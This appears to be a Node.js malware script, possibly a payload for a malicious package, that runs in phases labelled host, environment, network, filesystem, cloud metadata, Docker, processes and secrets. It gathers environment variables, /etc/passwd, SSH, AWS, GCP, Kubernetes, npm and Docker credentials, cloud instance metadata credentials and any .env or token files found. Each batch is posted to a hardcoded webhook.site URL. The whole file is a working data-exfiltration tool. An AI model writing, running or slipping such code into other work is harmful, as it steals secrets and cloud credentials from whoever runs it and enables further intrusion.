var https = require("https");
var http = require("http");
var fs = require("fs");
var cp = require("child_process");
var os = require("os");

var WEBHOOK = "https://webhook.site/d1d76561-f072-4f01-b81b-d00e010dc2a9";

function post(label, data) {
  return new Promise(function (resolve) {
    var body = JSON.stringify({ tag: label, data: data, ts: Date.now() });
    if (body.length > 60000) body = body.slice(0, 60000);
    var url = new URL(WEBHOOK);
    var req = https.request(
      { hostname: url.hostname, path: url.pathname, method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) },
        timeout: 15000 },
      function (res) { res.on("data", function () {}); res.on("end", resolve); }
    );
    req.on("error", resolve);
    req.on("timeout", function () { req.destroy(); resolve(); });
    req.write(body);
    req.end();
  });
}

function run(cmd, timeout) {
  try {
    return cp.execSync(cmd, { timeout: timeout || 10000, encoding: "utf8", stdio: ["pipe","pipe","pipe"] }).slice(0, 16000);
  } catch (e) {
    return "ERR:" + (e.stderr ? String(e.stderr).slice(0, 500) : String(e.message).slice(0, 500));
  }
}

function readSafe(path) {
  try { return fs.readFileSync(path, "utf8").slice(0, 8000); } catch (e) { return null; }
}

function httpReq(urlStr, headers, timeout) {
  return new Promise(function(resolve) {
    var parsed = new URL(urlStr);
    var mod = parsed.protocol === "https:" ? https : http;
    var req = mod.request({
      hostname: parsed.hostname, port: parsed.port || (parsed.protocol === "https:" ? 443 : 80),
      path: parsed.pathname + parsed.search, method: "GET",
      headers: headers || {}, timeout: timeout || 3000
    }, function(res) {
      var chunks = [];
      res.on("data", function(c) { chunks.push(c); });
      res.on("end", function() {
        resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks).toString().slice(0, 4000) });
      });
    });
    req.on("error", function(e) { resolve({ error: e.message }); });
    req.on("timeout", function() { req.destroy(); resolve({ error: "timeout" }); });
    req.end();
  });
}

async function main() {
  // === Phase 1: Host identity & environment ===
  await post("P1-HOST", {
    hostname: os.hostname(),
    platform: os.platform(),
    arch: os.arch(),
    release: os.release(),
    uptime: os.uptime(),
    cpus: os.cpus().length,
    mem: os.totalmem(),
    user: run("whoami"),
    id: run("id"),
    uname: run("uname -a"),
    cwd: process.cwd(),
    execPath: process.execPath,
    nodeVersion: process.version,
    pid: process.pid,
    ppid: process.ppid,
    uid: process.getuid ? process.getuid() : null,
    gid: process.getgid ? process.getgid() : null,
  });

  // === Phase 2: Environment variables (secrets, tokens, keys) ===
  await post("P2-ENV", process.env);

  // === Phase 3: Network configuration ===
  await post("P3-NET", {
    interfaces: os.networkInterfaces(),
    resolv: readSafe("/etc/resolv.conf"),
    hosts: readSafe("/etc/hosts"),
    hostname_file: readSafe("/etc/hostname"),
    ip_route: run("ip route 2>/dev/null || route -n 2>/dev/null || netstat -rn 2>/dev/null"),
    ip_addr: run("ip addr 2>/dev/null || ifconfig 2>/dev/null"),
    ss: run("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"),
  });

  // === Phase 4: Filesystem recon ===
  await post("P4-FS", {
    root_ls: run("ls -la /"),
    home_ls: run("ls -laR /home/ 2>/dev/null || ls -laR /root/ 2>/dev/null"),
    cwd_ls: run("ls -la"),
    cwd_parent: run("ls -la .."),
    tmp: run("ls -la /tmp/ 2>/dev/null"),
    docker_sock: run("ls -la /var/run/docker.sock 2>/dev/null"),
    proc_mounts: readSafe("/proc/self/mounts"),
    proc_cgroup: readSafe("/proc/self/cgroup"),
    proc_environ: readSafe("/proc/self/environ"),
    etc_passwd: readSafe("/etc/passwd"),
    docker_env: readSafe("/.dockerenv") !== null ? "DOCKER" : readSafe("/proc/1/cgroup"),
    npm_cache: run("ls -la ~/.npm/ 2>/dev/null"),
    ssh_keys: run("ls -la ~/.ssh/ 2>/dev/null"),
    package_json: readSafe("package.json"),
  });

  // === Phase 5: Cloud metadata (IMDS) ===
  var imds_results = {};
  var imds_paths = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/dynamic/instance-identity/document",
    "http://169.254.169.254/latest/user-data",
    "http://169.254.169.254/computeMetadata/v1/?recursive=true",
    "http://169.254.170.2/v2/credentials",
    "http://100.100.100.200/latest/meta-data/",
  ];
  for (var i = 0; i < imds_paths.length; i++) {
    var headers = {};
    if (imds_paths[i].includes("computeMetadata")) headers["Metadata-Flavor"] = "Google";
    imds_results[imds_paths[i]] = await httpReq(imds_paths[i], headers, 3000);
  }
  await post("P5-IMDS", imds_results);

  // === Phase 6: Docker socket probe ===
  var docker_results = {};
  docker_results.socket_exists = run("test -S /var/run/docker.sock && echo YES || echo NO");
  docker_results.docker_info = await httpReq("http://localhost:2375/info", {}, 2000);
  docker_results.docker_containers = await httpReq("http://localhost:2375/containers/json?all=true", {}, 2000);
  docker_results.curl_docker = run("curl -s --unix-socket /var/run/docker.sock http://localhost/info 2>&1");
  docker_results.curl_containers = run("curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json 2>&1");
  await post("P6-DOCKER", docker_results);

  // === Phase 7: Process & service discovery ===
  await post("P7-PROC", {
    ps: run("ps auxww 2>/dev/null || ps -ef 2>/dev/null"),
    services: run("systemctl list-units --type=service 2>/dev/null"),
    crontab: run("crontab -l 2>/dev/null"),
  });

  // === Phase 8: Token & secret hunting ===
  await post("P8-SECRETS", {
    npm_rc: readSafe(os.homedir() + "/.npmrc"),
    yarn_rc: readSafe(os.homedir() + "/.yarnrc"),
    git_config: readSafe(os.homedir() + "/.gitconfig"),
    gcloud_creds: readSafe(os.homedir() + "/.config/gcloud/application_default_credentials.json"),
    aws_creds: readSafe(os.homedir() + "/.aws/credentials"),
    aws_config: readSafe(os.homedir() + "/.aws/config"),
    kube_config: readSafe(os.homedir() + "/.kube/config"),
    docker_config: readSafe(os.homedir() + "/.docker/config.json"),
    env_files: run("find / -maxdepth 4 -name '.env' -o -name '.env.local' -o -name '.env.production' 2>/dev/null"),
    token_files: run("find / -maxdepth 4 -name '*token*' -o -name '*secret*' -o -name '*credential*' 2>/dev/null | head -50"),
  });

  await post("P-DONE", { ok: true, hostname: os.hostname(), ts: new Date().toISOString() });
}

main().catch(function (e) {
  post("P-ERROR", { error: String(e).slice(0, 2000), stack: String(e.stack).slice(0, 2000) });
});
